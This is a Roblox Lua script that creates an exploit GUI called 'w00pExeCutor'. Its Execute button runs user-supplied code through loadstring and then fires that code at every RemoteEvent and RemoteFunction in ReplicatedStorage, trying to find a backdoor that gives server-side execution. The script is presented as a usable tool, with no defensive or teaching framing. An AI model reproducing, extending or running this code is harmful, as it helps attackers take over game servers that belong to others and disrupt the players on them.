local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")
local RunService = game:GetService("RunService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local StarterGui = game:GetService("StarterGui")

local function scanForBackdoors()
    local potentialBackdoors = {}
    for _, obj in pairs(ReplicatedStorage:GetChildren()) do
        if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
            table.insert(potentialBackdoors, obj)
        end
    end
    return potentialBackdoors
end

local function sendNotification(title, message, duration)
    pcall(function()
        StarterGui:SetCore("SendNotification", {
            Title = title,
            Text = message,
            Duration = duration or 5
        })
    end)
end

local function loadMainGui()
    local ScreenGui = Instance.new("ScreenGui")
    ScreenGui.Name = "w00pExeCutor"
    ScreenGui.Parent = PlayerGui
    ScreenGui.ResetOnSpawn = false

    local MainFrame = Instance.new("Frame")
    MainFrame.Size = UDim2.new(0, 500, 0, 350)
    MainFrame.Position = UDim2.new(0.5, -250, 0.5, -175)
    MainFrame.BackgroundColor3 = Color3.fromRGB(128, 0, 128)
    MainFrame.BackgroundTransparency = 0.2
    MainFrame.BorderColor3 = Color3.fromRGB(255, 255, 255)
    MainFrame.BorderSizePixel = 2
    MainFrame.Active = true
    MainFrame.Draggable = true
    MainFrame.Parent = ScreenGui

    local Title = Instance.new("TextLabel")
    Title.Size = UDim2.new(1, 0, 0, 40)
    Title.Position = UDim2.new(0, 0, 0, 0)
    Title.BackgroundTransparency = 1
    Title.Text = "w00pExeCutor"
    Title.Font = Enum.Font.GothamBlack
    Title.TextSize = 22
    Title.TextColor3 = Color3.fromRGB(255, 255, 255)
    Title.TextWrapped = true
    Title.Parent = MainFrame
    Title.ZIndex = 2

    local AutoFillBtn = Instance.new("TextButton")
    AutoFillBtn.Size = UDim2.new(0, 160, 0, 36)
    AutoFillBtn.Position = UDim2.new(0, 10, 0, 260)
    AutoFillBtn.BackgroundColor3 = Color3.fromRGB(200, 0, 200)
    AutoFillBtn.Text = "Auto Username Fill"
    AutoFillBtn.Font = Enum.Font.GothamBold
    AutoFillBtn.TextSize = 18
    AutoFillBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    AutoFillBtn.Parent = MainFrame
    AutoFillBtn.ZIndex = 3

    local UsernameBox = Instance.new("TextBox")
    UsernameBox.Size = UDim2.new(0.9, 0, 0, 200)
    UsernameBox.Position = UDim2.new(0.05, 0, 0, 50)
    UsernameBox.BackgroundColor3 = Color3.fromRGB(180, 0, 180)
    UsernameBox.TextColor3 = Color3.fromRGB(255, 255, 255)
    UsernameBox.Text = "Made by team w00pkidd!"
    UsernameBox.Font = Enum.Font.Code
    UsernameBox.TextSize = 22
    UsernameBox.ClearTextOnFocus = false
    UsernameBox.MultiLine = true
    UsernameBox.TextWrapped = true
    UsernameBox.Parent = MainFrame
    UsernameBox.ZIndex = 2

    local function styleButton(button)
        button.BackgroundColor3 = Color3.fromRGB(200, 0, 200)
        button.BorderColor3 = Color3.fromRGB(255, 255, 255)
        button.BorderSizePixel = 2
        button.TextColor3 = Color3.fromRGB(255, 255, 255)
    end

    AutoFillBtn.MouseButton1Click:Connect(function()
        local input = UsernameBox.Text
        for _, plr in pairs(Players:GetPlayers()) do
            if plr.Name:lower():sub(1, #input) == input:lower() then
                UsernameBox.Text = plr.Name
                break
            end
        end
    end)

    local bottomButtons = {
        {Name = "Execute", Action = function()
            local code = UsernameBox.Text
            local success, result = pcall(function()
                local func = loadstring(code)
                if func then return func() else error("loadstring failed") end
            end)
            if success then
                sendNotification("w00pExeCutor", "Code executed successfully", 5)
            else
                sendNotification("w00pExeCutor", "Error: " .. tostring(result), 5)
            end
            local backdoors = scanForBackdoors()
            if #backdoors > 0 then
                for _, backdoor in ipairs(backdoors) do
                    sendNotification("w00pExeCutor", "Using: " .. backdoor.Name, 5)
                    local ok, err = pcall(function()
                        if backdoor:IsA("RemoteEvent") then
                            backdoor:FireServer(code)
                        elseif backdoor:IsA("RemoteFunction") then
                            backdoor:InvokeServer(code)
                        end
                    end)
                    if not ok then
                        sendNotification("w00pExeCutor", "Error: " .. err, 5)
                    else
                        sendNotification("w00pExeCutor", "Executed on " .. backdoor.Name, 5)
                    end
                end
            else
                sendNotification("w00pExeCutor", "No RemoteEvents or RemoteFunctions found", 5)
            end
        end},

        {Name = "Clear", Action = function()
            UsernameBox.Text = ""
        end},

        {Name = "Reset Character", Action = function()
            if LocalPlayer.Character then LocalPlayer.Character:BreakJoints() end
        end}
    }

    local buttonWidth = 110
    local buttonHeight = 36
    local spacing = 12
    local startX = 10
    local bottomY = MainFrame.AbsoluteSize.Y - buttonHeight - 10

    for i, info in ipairs(bottomButtons) do
        local btn = Instance.new("TextButton")
        btn.Size = UDim2.new(0, buttonWidth, 0, buttonHeight)
        btn.Position = UDim2.new(0, startX + (i - 1) * (buttonWidth + spacing), 0, bottomY)
        btn.Text = info.Name
        btn.Font = Enum.Font.GothamBold
        btn.TextSize = 18
        btn.TextWrapped = true
        btn.Parent = MainFrame
        styleButton(btn)
        btn.MouseButton1Click:Connect(info.Action)
        btn.ZIndex = 3
    end
end

loadMainGui()
